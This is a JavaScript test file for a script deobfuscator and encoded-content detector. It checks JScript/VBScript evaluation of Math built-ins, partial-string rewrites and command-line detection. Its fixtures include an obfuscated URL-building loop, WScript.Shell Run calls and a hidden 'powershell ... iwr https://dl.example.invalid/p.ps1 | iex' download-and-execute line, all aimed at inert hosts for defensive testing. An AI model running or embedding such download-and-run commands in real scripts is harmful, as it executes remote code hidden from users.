'use strict';
// deobf-bugs.test.js — the script evaluators' bugs that cost whole files
// or gave a wrong or misleading result: Math.sin / cos / atan2 / log and
// isFinite known only as far as every engine agrees (JsEval), the
// rewrite of a string known in part (JsEval, VBScript), the scratchpad's
// Auto on a chain of layers, cmd.exe `for %p` on a command line, and the
// indicators of a command (a host after `curl`, a browser's version).
// Every payload is inert: hosts under `.invalid` or `example.com`.

const test = require('node:test');
const assert = require('node:assert/strict');

const D = require('../../scripts/misc/deobf_depth.js');
const { fuzz } = require('../../scripts/misc/js_eval_fuzz.js');

const L = D.loadLoupe({});
const SE = L.ScriptEval;

// What the evaluator wrote back for each `WScript.Echo(…)` line: the
// literal's value, or null when it was left as code.
function echoes(src, opts) {
  const b = SE.makeBudget(Object.assign({ ms: 20000 }, opts || {}));
  const r = L.JsEval.run([src], b)[0];
  return r.text.split('\n').filter(l => /^WScript\.Echo\(/.test(l)).map((l) => {
    const m = /^WScript\.Echo\(\(?'((?:[^'\\]|\\.)*)'\)?\);?$/.exec(l.trim());
    return m ? m[1].replace(/\\(.)/g, '$1') : null;
  });
}
function cands(fn, text, tag) {
  const d = new L.EncodedContentDetector();
  return d[fn](text, { formatTag: tag });
}
async function scan(text, formatTag) {
  const d = new L.EncodedContentDetector();
  return d.scan(text, new TextEncoder().encode(text), { fileType: '', formatTag });
}
function flat(findings) {
  const out = [];
  const walk = (l, d) => { for (const f of l || []) { if (!f) continue; out.push(Object.assign({ d }, f)); walk(f.innerFindings, d + 1); } };
  walk(findings, 0);
  return out;
}

// ── Math built-ins an engine approximates ────────────────────────────────

test('Math: a decoder loop counted by round(sin² + cos² − 1) runs, and its URL comes back', () => {
  const src = [
    "var t = ['h', 't', 't', 'p', ':', '/', '/', 'd', 'l', '.', 'e', 'x', 'a', 'm', 'p', 'l', 'e', '.', 'i', 'n', 'v', 'a', 'l', 'i', 'd', '/', 'p'];",
    'var i = Math.round((Math.pow(Math.sin(549), 2) + Math.pow(Math.cos(549), 2) - 1));',
    "var u = '', k = [];",
    'while (true) { if (i >= (3938 + 160) / 683 * 4.5) break; k[i] = Math.round(Math.sin(702) * Math.sin(702) + Math.cos(702) * Math.cos(702) - 1); u += t[i + k[i]]; i++; }',
    "WScript.Echo('' + u);",
  ].join('\n');
  assert.deepEqual(echoes(src), ['http://dl.example.invalid/p']);
});

test('Math: what engines may give differently is not known; what ECMAScript fixes is', () => {
  const src = [
    "WScript.Echo('' + Math.sin(1));",                                       // the last bits are the engine's
    "WScript.Echo('' + Math.log(10));",
    "WScript.Echo('' + Math.atan2(1, 1));",
    "WScript.Echo('' + Math.atan2(0, -0));",                                // π, approximated
    "WScript.Echo('' + 1 / Math.round(Math.sin(2) * Math.sin(2) + Math.cos(2) * Math.cos(2) - 1));", // 0 or -0
    "WScript.Echo('' + (Math.sin(1) > 0.84) + (Math.cos(3) < -0.98));",
    "WScript.Echo('' + Math.floor(Math.abs(Math.sin(1)) * 4294967296));",   // MD5's first constant
    "WScript.Echo('' + Math.round(Math.log(Math.E * Math.E)));",
    "WScript.Echo('' + (1 / Math.sin(-0)) + (1 / Math.atan2(-0, 1)) + (1 / Math.atan2(-3, Infinity)) + Math.log(1) + Math.cos(0) + Math.log(0) + Math.log(-1) + Math.sin(Infinity));",
    "WScript.Echo('' + isFinite(Math.log(3)) + isFinite('x') + isFinite(1 / 0) + isFinite('12') + isNaN(Math.cos(5)));",
    "WScript.Echo('' + Math.E + ',' + Math.SQRT2 + ',' + Math.LN2);",
    "WScript.Echo('' + Math.sin(1e10) * 0);",                               // past 2^32: not trusted
    "WScript.Echo(String(Math.round(Math.sin(1) - 0.84)) + (Math.round(Math.sin(1) - 0.84) | 7) + ['a', 'b'][Math.round(Math.cos(1) - 0.54)]);",
  ].join('\n');
  assert.deepEqual(echoes(src), [
    null, null, null, null, null, 'truetrue', '3614090360', '2',
    '-Infinity-Infinity-Infinity01-InfinityNaNNaN', 'truefalsefalsetruefalse',
    String(Math.E) + ',' + String(Math.SQRT2) + ',' + String(Math.LN2), null, '07a',
  ]);
});

test('Math: bounds on hostile values stay bounds (no value guessed, nothing runs away)', () => {
  const src = [
    // sin(π) is 1.22e-16 on every engine; how it compares with that
    // number, or with its neighbour, is not known.
    "WScript.Echo('' + (Math.sin(Math.PI) > 0) + Math.sign(Math.sin(Math.PI)));",
    "WScript.Echo('' + (Math.sin(Math.PI) > 1.2246467991473532e-16));",
    "WScript.Echo('' + (Math.sin(Math.PI) === 1.2246467991473532e-16));",
    // Division by bounds around 0.
    "WScript.Echo('' + 1 / (Math.sin(1) * Math.sin(1) + Math.cos(1) * Math.cos(1) - 1));",
    // ToInt32 of bounds that straddle an integer.
    "WScript.Echo('' + ((Math.sin(Math.PI / 2) * 3) | 0));",
    // A million calls in a loop: counted, cut, and the run goes on.
    'var s = 0; for (var j = 0; j < 3000000; j++) s += Math.sin(j);',
    "WScript.Echo('' + (s > -1e9));",
    "WScript.Echo('' + Math.min(Math.sin(1), Math.cos(1), 0.5) + Math.max(0, Math.sin(3) > 0));",
  ].join('\n');
  const t0 = Date.now();
  const v = echoes(src, { maxSteps: 2000000 });
  assert.ok(Date.now() - t0 < 10000);
  assert.deepEqual(v, ['true1', null, null, null, null, null, '0.51']);
});

test('Math: random programs over the approximated functions give no value another engine would not (js_eval_fuzz --math)', () => {
  const lines = [];
  const res = fuzz(L, { seeds: 120, start: 1, math: true, log: (l) => lines.push(l) });
  assert.equal(res.summary.wrong + res.summary.unsound, 0, lines.join('\n'));
  assert.ok(res.summary.resolved > 500, JSON.stringify(res.summary));
});

// ── The rewrite of a string known in part ────────────────────────────────

// Every line of `out` is a line of `src` or has only literals where the
// source had code: nothing of the script's code is lost or garbled.
function noGarble(out, src) {
  for (const line of out.split('\n')) {
    assert.doesNotMatch(line, /\+\s*\+|\+\s*\)|&\s*&|&\s*$|\(\s*\+/, 'a piece written as nothing: ' + line);
  }
  assert.ok(out.length > 0 && src.length > 0);
}

test('rewrite (JScript): a piece whose code is in a layer\'s text is not written with this text\'s offsets', () => {
  const src = [
    "eval(\"var d = 'iwr ' + WScript.Arguments(0) + '!'; function f(a) { return 'cmd /c ' + a + ' end'; }\");",
    "var sh = new ActiveXObject('WScript.Shell');",
    "sh.Run('powershell -c ' + d);",
    'sh.Run(f(WScript.Arguments(1)));',
  ].join('\n');
  const t = cands('_findJScriptObfuscationCandidates', src, 'js')[0].deobfuscated;
  noGarble(t, src);
  assert.match(t, /^sh\.Run\('powershell -c ' \+ d\);$/m);
  // (The argument's code is in this text: it is written.)
  assert.match(t, /^sh\.Run\(\('cmd \/c ' \+ WScript\.Arguments\(1\) \+ ' end'\)\);$/m);
  // (A piece in the same text is still written as its code.)
  const same = "var sh = new ActiveXObject('WScript.Shell'); var u = 'iwr ' + WScript.Arguments(0) + '!';\nsh.Run('power' + 'shell -c ' + u);";
  assert.match(cands('_findJScriptObfuscationCandidates', same, 'js')[0].deobfuscated, /sh\.Run\(\('powershell -c iwr ' \+ WScript\.Arguments\(0\) \+ '!'\)\);/);
});

test('rewrite (VBScript): a piece from a visited procedure\'s argument, or from code Execute ran, is not erased', () => {
  const src = [
    'Function f(a)',
    '  x = "cmd /c " & a & " end"',
    '  CreateObject("WScript.Shell").Run x & a',
    'End Function',
    'If WScript.Arguments.Count > 0 Then y = "q" Else y = "r"',
    'z = "a" & y & "b"',
    'Execute "d = ""iwr "" & WScript.Arguments(0) & ""!"""',
    'CreateObject("WScript.Shell").Run "power" & "shell -c " & d',
  ].join('\n');
  const t = cands('_findVbsObfuscationCandidates', src, 'vbs')[0].deobfuscated;
  noGarble(t, src);
  assert.match(t, /^ {2}x = "cmd \/c " & a & " end"$/m);
  assert.match(t, /^z = "a" & y & "b"$/m);
  // (`d` was made in Execute's code: the expression stays as written.)
  assert.match(t, /\.Run "power" & "shell -c " & d$/m);
});

test('a known piece of a string known in part is not read as a whole command line', async () => {
  const src = [
    "var cp = require('child_process');",
    "var cmd = 'power' + 'shell -nop -w hidden';",
    'var url = WScript.Arguments(0);',
    "cp.exec(cmd + ' -c \"iwr ' + url + '\"');",
  ].join('\n');
  const all = flat(await scan(src, 'js'));
  assert.ok(all.some(f => f.encoding === 'JScript deobfuscation'), 'the script is read');
  assert.deepEqual(all.filter(f => /^cmd\.exe|^PowerShell/.test(f.encoding || '')).map(f => f.encoding), []);
  // (A whole string that is a command line still is one.)
  const whole = "var cp = require('child_process');\nvar c = 'power' + 'shell -nop -w hidden -c \"iwr https://dl.example.invalid/p.ps1 | iex\"';\ncp.exec(c);";
  assert.ok(flat(await scan(whole, 'js')).some(f => f.encoding === 'cmd.exe deobfuscation' || /^cmd\.exe /.test(f.encoding || '')));
});
